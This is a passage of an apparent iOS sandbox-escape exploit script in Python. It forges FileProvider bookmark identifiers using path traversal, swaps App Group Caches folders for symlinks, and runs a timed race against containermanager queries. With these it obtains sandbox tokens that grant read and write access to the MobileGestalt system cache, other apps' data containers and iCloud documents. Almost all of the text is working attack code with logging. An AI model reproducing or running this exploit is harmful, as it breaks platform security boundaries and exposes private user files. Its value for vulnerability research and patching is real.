    CM.container_query_get_single_result.argtypes = [c_void]
    CM.container_object_get_path.restype = ctypes.c_char_p
    CM.container_object_get_path.argtypes = [c_void]
    CM.container_copy_sandbox_token.restype = c_void
    CM.container_copy_sandbox_token.argtypes = [c_void]
    libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
    libc.free.argtypes = [c_void]

    def _group_array(g):
        arr = libxpc.xpc_array_create(None, 0)
        st = libxpc.xpc_string_create(g.encode())
        libxpc.xpc_array_append_value(arr, st)
        return arr

    def _query(g, part, flags):
        q = CM.container_query_create()
        if not q:
            return None, None
        CM.container_query_set_class(q, 7)
        CM.container_query_set_group_identifiers(q, _group_array(g))
        CM.container_query_operation_set_part(q, part)
        CM.container_query_operation_set_flags(q, flags)
        res = CM.container_query_get_single_result(q)
        path = None
        if res:
            pp = CM.container_object_get_path(res)
            if pp:
                path = pp.decode("utf-8", "replace")
        tok = None
        if res:
            tp = CM.container_copy_sandbox_token(res)
            if tp:
                tok = ctypes.string_at(tp).decode("utf-8", "replace")
                libc.free(tp)
        CM.container_query_free(q)
        return path, tok

    groups = chosen_groups()
    log("[*] bundle=%s  app groups=%s" % (current_bundle_id(), groups))
    chosen = None
    for g in groups:
        path, _ = _query(g, 0, 0x900000001)
        log("[*] app group", g, "container:", path)
        if path:
            chosen = (g, path)
            break
    if not chosen:
        sys.exit("[-] no App Group container found (app has no com.apple.security.application-groups entitlement?)")
    g, container = chosen
    caches = container + "/Library/Caches"
    backup = caches + ".hotd0g_bak"
    token = None
    try:
        try:
            os.makedirs(container + "/Library", exist_ok=True)
        except Exception as ex:
            log("[!] mkdir Library:", repr(ex))
        if os.path.islink(caches):
            os.unlink(caches)
        if not os.path.exists(caches):
            os.makedirs(caches)
        if os.path.exists(backup):
            log("[!] backup already exists:", backup)
        else:
            os.rename(caches, backup)
            os.symlink(MG_CACHES, caches)
            log("[*] Caches symlink installed ->", MG_CACHES)
            for flags in (0x8100000000, 0x0900000000, 0x0800000000):
                path, tok = _query(g, 3, flags)
                log("[*] query flags=0x%x path=%s token=%s" % (
                    flags, path, "yes" if tok else "no"))
                if tok:
                    log("[*] token path:", next((p for p in tok.split(";") if p.startswith("/")), "?"))
                    log("[*] token preview:", tok[:200])
                    token = tok
                    break
    finally:
        try:
            if os.path.islink(caches):
                os.unlink(caches)
            if os.path.exists(backup) and not os.path.exists(caches):
                os.rename(backup, caches)
                log("[*] restored original Caches")
        except Exception as ex:
            log("[!] restore error:", repr(ex))
    if not token:
        sys.exit("[-] no token from container_query")
    h = _consume(token.encode()) if _consume else -1
    log("[*] advance consume handle:", h)
    log("[*] MG caches exists=%s readable=%s writable=%s" % (
        os.path.exists(MG_CACHES), os.access(MG_CACHES, os.R_OK),
        os.access(MG_CACHES, os.W_OK)))
    try:
        show_target(MG_CACHES, dump=("--dump" in sys.argv[1:]))
    except Exception as ex:
        log("[-] show_target:", repr(ex))
    sys.exit(0)

# ================= phase 1: control getVoiceShortcutsWithCompletion: =================
log("\n===== STAGE 1: control getVoiceShortcutsWithCompletion: =====")
args = rpc("getVoiceShortcutsWithCompletion:", "v24@0:8@?16", [None],
           'v24@?0@"NSArray"8@"NSError"16')
if args:
    arr = args[1] if len(args) > 1 else 0
    er = args[2] if len(args) > 2 else 0
    log("[+] control reply args:", len(args), "count=",
        msg(arr, "count", ctypes.c_ulong) if arr else None, "error=", err_text(er))
else:
    log("[-] control: no decoded reply")
    sys.exit(0)

# ================= phase 2: hd_grant -> Mobile Documents =================
base = "/private/var/mobile/Library/Mobile Documents"
log("\n===== STAGE 2: hd_grant(Mobile Documents) =====")
log("before: exists=%s readable=%s listable=%s" % (
    os.path.exists(base), os.access(base, os.R_OK), os.access(base, os.X_OK)))

bm_base = bookmark_for(base)
if bm_base:
    st = do_resolve(bm_base)
    if st:
        w = st.get("wrapper", 0)
        if w:
            sc, resolved = wrapper_scope(w)
            log("[*] wrapper url:", resolved, " scope len:",
                msg(sc, "length", ctypes.c_ulong) if sc else 0)
            consume(sc)
        else:
            log("[-] wrapper nil; error:", err_text(st.get("error", 0)))
        log("after: readable=%s listable=%s" % (os.access(base, os.R_OK), os.access(base, os.X_OK)))
        try:
            log("listdir head:", os.listdir(base)[:8])
        except Exception as ex:
            log("listdir:", repr(ex))
else:
    log("[-] no bookmark for base path")

# ================= phase 3: carrier bookmark -> fp identifier =================
carrier_path = base + "/com~apple~CloudDocs"
log("\n===== STAGE 3: carrier bookmark =====")
log("carrier exists:", os.path.exists(carrier_path))
carrier = bookmark_for(carrier_path)
if not carrier:
    sys.exit("[-] no carrier bookmark (iCloud Drive off? path missing?)")
cbytes = nsdata_bytes(carrier)
log("[*] carrier bookmark:", len(cbytes), "bytes")
rec = bm_record(cbytes, 0x2070)
if not rec:
    sys.exit("[-] bookmark has no record 0x2070 (FileProvider id)")
ty, fp = rec
fpid = fp.decode("utf-8", "replace")
log("[*] 0x2070 type=0x%x fpid=%s" % (ty, fpid))
parts = fpid.split("/")
if len(parts) < 4:
    sys.exit("[-] unexpected fpid")
blob = parts[1]
domain = parts[3]
log("[*] blob length:", len(blob), " domain:", domain)

# ================= phase 4: forge bookmark for the target =================
if RACE:
    TARGET = "/private/var/mobile/Containers/Shared/AppGroup"
else:
    TARGET = sys.argv[1] if len(sys.argv) > 1 else "/private/var/mobile/Containers/Data/Application"
MEDIA = "/private/var/mobile/Media"
CONT = "/private/var/mobile/Containers"
LIB = "/private/var/mobile/Library"
log("\n===== STAGE 4: forge target =====")
log("target:", TARGET)

if TARGET == MEDIA or TARGET.startswith(MEDIA + "/"):
    route = "photos"
    item = "../../../../../Media" + TARGET[len(MEDIA):]
    newfpid = "fp:/%s/com.apple.mobileslideshow.PhotosFileProvider//%s" % (blob, item)
elif TARGET.startswith(CONT + "/"):
    route = "photos"
    item = "../../../../" + TARGET[len(CONT) + 1:]
    newfpid = "fp:/%s/com.apple.mobileslideshow.PhotosFileProvider//%s" % (blob, item)
elif TARGET == LIB or TARGET.startswith(LIB + "/"):
    route = "localstorage-fid"
    try:
        ino = os.stat(TARGET).st_ino
    except OSError as ex:
        sys.exit("[-] cannot stat target for inode: %r" % (ex,))
    log("[*] LocalStorage fid route, inode:", ino)
    newfpid = "fp:/%s/com.apple.FileProvider.LocalStorage//fid=%d" % (blob, ino)
else:
    sys.exit("[-] target must be under /private/var/mobile/{Media,Containers,Library}")

log("[*] route:", route)
log("[*] forged fpid:", newfpid[:200])
forged = bm_rebuild(cbytes, 0x2070, newfpid.encode("utf-8"), 0x0101)
log("[*] forged bookmark:", len(forged), "bytes")
fbm = nsdata_from_bytes(forged)

st2 = do_resolve(fbm)
if not st2:
    sys.exit("[-] no reply")
w2 = st2.get("wrapper", 0)
if not w2:
    log("[-] forged resolve: wrapper nil; error:", err_text(st2.get("error", 0)))
    sys.exit(0)

sc2, resolved2 = wrapper_scope(w2)
log("[*] resolved url:", resolved2)
log("[*] scope len:", msg(sc2, "length", ctypes.c_ulong) if sc2 else 0)
h2 = consume(sc2)
log("[*] after consume: exists=%s readable=%s writable=%s listable=%s" % (
    os.path.exists(TARGET), os.access(TARGET, os.R_OK),
    os.access(TARGET, os.W_OK), os.access(TARGET, os.X_OK)))
try:
    entries = os.listdir(TARGET)
    log("[+] LISTED", len(entries), "entries:", entries[:10])
    for e in entries[:3]:
        log("   ", e)
except Exception as ex:
    log("[-] listdir failed:", repr(ex))
log("[*] done")

if RW and not RACE:
    rw_report(TARGET, protect=("Accounts" in TARGET))

if "--dump" in sys.argv[1:] and not RACE:
    try:
        show_target(TARGET, dump=True)
    except Exception as ex:
        log("[-] show_target:", repr(ex))

# ================= --race: SystemGroup MobileGestalt via App Group swap (27.3+) =================
if RACE:
    import time
    import random
    import stat
    AP = "/private/var/mobile/Containers/Shared/AppGroup"
    MGC = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache"
    MGG = MGC + "/Library/Caches"
    RACE_LINK = MGC
    if RACE_TARGET:
        STAGE = AP + "/.hotd0g_stage_%d" % os.getpid()
        try:
            os.makedirs(STAGE + "/Library", exist_ok=True)
            _sc = STAGE + "/Library/Caches"
            if os.path.islink(_sc):
                os.unlink(_sc)
            if not os.path.lexists(_sc):
                os.symlink(RACE_TARGET, _sc)
            RACE_LINK = STAGE
            log("[*] race stage:", STAGE, "Library/Caches ->", RACE_TARGET)
        except OSError as ex:
            log("[!] race stage:", repr(ex))
    log("\n===== RACE: SystemGroup MobileGestalt via App Group container swap =====")

    try:
        CM = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    except OSError as ex:
        sys.exit("[!] containermanager: %r" % (ex,))
    CM.container_query_create.restype = c_void
    CM.container_query_create.argtypes = []
    CM.container_query_free.argtypes = [c_void]
    CM.container_query_set_class.argtypes = [c_void, ctypes.c_uint64]
    CM.container_query_set_group_identifiers.argtypes = [c_void, c_void]
    CM.container_query_operation_set_part.argtypes = [c_void, ctypes.c_uint64]
    CM.container_query_operation_set_flags.argtypes = [c_void, ctypes.c_uint64]
    CM.container_query_get_single_result.restype = c_void
    CM.container_query_get_single_result.argtypes = [c_void]
    CM.container_object_get_path.restype = ctypes.c_char_p
    CM.container_object_get_path.argtypes = [c_void]
    CM.container_copy_sandbox_token.restype = c_void
    CM.container_copy_sandbox_token.argtypes = [c_void]
    libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")
    libc.free.argtypes = [c_void]

    def _garr(g):
        arr = libxpc.xpc_array_create(None, 0)
        st = libxpc.xpc_string_create(g.encode())
        libxpc.xpc_array_append_value(arr, st)
        return arr

    def _q(g, part, flags):
        q = CM.container_query_create()
        if not q:
            return None, None
        CM.container_query_set_class(q, 7)
        CM.container_query_set_group_identifiers(q, _garr(g))
        CM.container_query_operation_set_part(q, part)
        CM.container_query_operation_set_flags(q, flags)
        res = CM.container_query_get_single_result(q)
        path = None
        if res:
            pp = CM.container_object_get_path(res)
            if pp:
                path = pp.decode("utf-8", "replace")
        tok = None
        if res:
            tp = CM.container_copy_sandbox_token(res)
            if tp:
                tok = ctypes.string_at(tp).decode("utf-8", "replace")
                libc.free(tp)
        CM.container_query_free(q)
        return path, tok

    groups_here = chosen_groups()
    log("[*] bundle=%s  app groups=%s" % (current_bundle_id(), groups_here))
    if not groups_here:
        sys.exit("[-] no com.apple.security.application-groups entitlement for this app; class-7 AppGroup route needs one")
    candidates = []
    for g0 in groups_here:
        p0, _ = _q(g0, 0, 0x900000001)
        log("[*] race group", g0, "container:", p0)
        if p0:
            candidates.append((g0, p0))
    if not candidates:
        sys.exit("[-] no App Group container found")
    grp, container = candidates[0]
    if CLEAN:
        cleanup_duplicates(AP, grp, container)
        try:
            p9, _ = _q(grp, 0, 0x900000001)
            emit("after cleanup container:", p9)
        except Exception as ex:
            emit("after cleanup query FAIL:", repr(ex))
        sys.exit(0)
    def race_one(grp, container):
        backup = AP + "/.hotd0g_swap_backup_" + os.path.basename(container)
        try:
            p3, tok3 = _q(grp, 3, 0xA300000000)
            log("[*] qtest part3 flags=0xA300000000 (no swap): path=%s token=%s" % (
                p3, "yes" if tok3 else "no"))
        except Exception as ex:
            log("[!] qtest:", repr(ex))
        try:
            import plistlib
            names = []
            for nm in os.listdir(AP):
                meta = AP + "/" + nm + "/.com.apple.mobile_container_manager.metadata.plist"
                if os.path.exists(meta):
                    try:
                        with open(meta, "rb") as fh:
                            md = plistlib.load(fh)
                        if md.get("MCMMetadataIdentifier") == grp:
                            names.append(nm)
                    except Exception:
                        pass
            log("[*] containers with group id:", names)
        except Exception as ex:
            log("[!] container scan:", repr(ex))

        # recover leftovers from an interrupted attempt
        try:
            if os.path.islink(container):
                os.unlink(container)
            if os.path.exists(backup) and not os.path.exists(container):
                os.rename(backup, container)
                log("[*] recovered stale swap backup")
        except OSError as ex:
            log("[!] stale backup recovery:", repr(ex))

        tst = AP + "/.hotd0g_perm_%d" % os.getpid()
        try:
            if os.path.lexists(tst):
                os.unlink(tst)
            os.symlink("/private/tmp", tst)
            os.unlink(tst)
            pw = True
        except OSError as ex:
            pw = False
            log("[!] parentWrite:", repr(ex))
        log("[*] parentWrite symlink:", pw)
        if not pw:
            sys.exit("[-] no write in AppGroup parent (hotd0g grant failed?)")

        token = None
        try:
            for attempt in range(120):
                try:
                    np, _ = _q(grp, 0, 0x900000001)
                except Exception as ex:
                    np = None
                    log("[!] refresh container:", repr(ex))
                if not np:
                    log("[!] refresh: no container path; stopping")
                    break
                if np != container:
                    log("[*] container drifted:", container, "->", np)
                    container = np
                    backup = AP + "/.hotd0g_swap_backup_" + os.path.basename(container)

                if os.path.islink(container):
                    os.unlink(container)
                if os.path.exists(backup) and not os.path.exists(container):
                    os.rename(backup, container)
                try:
                    st = os.lstat(container)
                    if not stat.S_ISDIR(st.st_mode):
                        log("[!] container is not a dir; stopping")
                        break
                except OSError as ex:
                    log("[!] lstat container:", repr(ex))
                    break

                try:
                    libdir = container + "/Library"
                    os.makedirs(libdir, exist_ok=True)
                    caches = libdir + "/Caches"
                    if os.path.islink(caches):
                        os.unlink(caches)
                    if not os.path.exists(caches):
                        os.mkdir(caches)
                    elif not os.path.isdir(caches):
                        os.unlink(caches)
                        os.mkdir(caches)
                except OSError as ex:
                    log("[!] ensure real Caches:", repr(ex))
                    break

                delay = attempt * 2 + random.randint(0, 1)
                sym = AP + "/.hotd0g_sw_%d_%d" % (os.getpid(), attempt)
                if os.path.lexists(sym):
                    os.unlink(sym)
                try:
                    os.symlink(RACE_LINK, sym)
                except OSError as ex:
                    log("[!] symlink:", repr(ex))
                    break

                ready = threading.Event()
                out = {}

                def worker():
                    q = CM.container_query_create()
                    if not q:
                        ready.set()
                        return
                    CM.container_query_set_class(q, 7)
                    CM.container_query_set_group_identifiers(q, _garr(grp))
                    CM.container_query_operation_set_part(q, 3)
                    CM.container_query_operation_set_flags(q, 0xA300000000)
                    ready.set()
                    out["t_start"] = time.perf_counter()
                    res = CM.container_query_get_single_result(q)
                    out["t_end"] = time.perf_counter()
                    out["res"] = bool(res)
                    if res:
                        pp = CM.container_object_get_path(res)
                        if pp:
                            out["path"] = pp.decode("utf-8", "replace")
                        tp = CM.container_copy_sandbox_token(res)
                        if tp:
                            out["token"] = ctypes.string_at(tp).decode("utf-8", "replace")
                            libc.free(tp)
                    CM.container_query_free(q)

                th = threading.Thread(target=worker)
                th.start()
                ready.wait(5)
                t0 = time.perf_counter()
                while (time.perf_counter() - t0) * 1000000.0 < delay:
                    pass
                moved = False
                linked = False
                try:
                    os.rename(container, backup)
                    moved = True
                    os.rename(sym, container)
                    linked = True
                    t_swap = time.perf_counter()
                except OSError as ex:
                    t_swap = time.perf_counter()
                    log("[!] swap:", repr(ex))
                th.join(10)
                try:
                    if linked and os.path.islink(container):
                        os.unlink(container)
                    if os.path.lexists(sym):
                        os.unlink(sym)
                    if moved and os.path.exists(backup) and not os.path.exists(container):
                        os.rename(backup, container)
                except OSError as ex:
                    log("[!] cleanup:", repr(ex))

                tok = out.get("token")
                path = out.get("path")
                ts = out.get("t_start")
                te = out.get("t_end")
                dt_swap = ((t_swap - ts) * 1e6) if ts else -1
                dur = ((te - ts) * 1e6) if (ts and te) else -1
                log("attempt %d delay=%d res=%s path=%s token=%s dt_swap=%.0f dur=%.0f" % (
                    attempt, delay, out.get("res"), path, "yes" if tok else "no",
                    dt_swap, dur))
                _want = RACE_TARGET if RACE_TARGET else "systemgroup.com.apple.mobilegestaltcache"
                if tok and _want in tok:
                    token = tok
                    log("[*] RACE WIN token path:",
                        next((p for p in tok.split(";") if p.startswith("/")), "?"))
                    log("[*] token preview:", tok[:200])
                    break
        finally:
            try:
                if os.path.islink(container):
                    os.unlink(container)
                if os.path.exists(backup) and not os.path.exists(container):
                    os.rename(backup, container)
                    log("[*] restored original container")
            except OSError as ex:
                log("[!] final restore:", repr(ex))

        return token

    token = None
    for grp, container in candidates:
        log("[*] ===== race try group: %s =====" % grp)
        token = race_one(grp, container)
        if token:
            break
        log("[-] group", grp, "race failed; trying next group")

    if not token:
        sys.exit("[-] race: no MobileGestalt token")
    h = _consume(token.encode()) if _consume else -1
    log("[*] race consume handle:", h)
    if RACE_TARGET:
        if RW:
            rw_report(RACE_TARGET)
        else:
            show_target(RACE_TARGET, dump=("--dump" in sys.argv[1:]))
        sys.exit(0)
    log("[*] MG caches exists=%s readable=%s writable=%s" % (
        os.path.exists(MGG), os.access(MGG, os.R_OK), os.access(MGG, os.W_OK)))
    try:
        log("[+] MG caches listdir:", os.listdir(MGG)[:10])
        pl = MGG + "/com.apple.MobileGestalt.plist"
        log("[*] plist exists:", os.path.exists(pl),
            "size:", os.path.getsize(pl) if os.path.exists(pl) else -1)
    except Exception as ex:
        log("[-] MG listdir:", repr(ex))
    sys.exit(0)
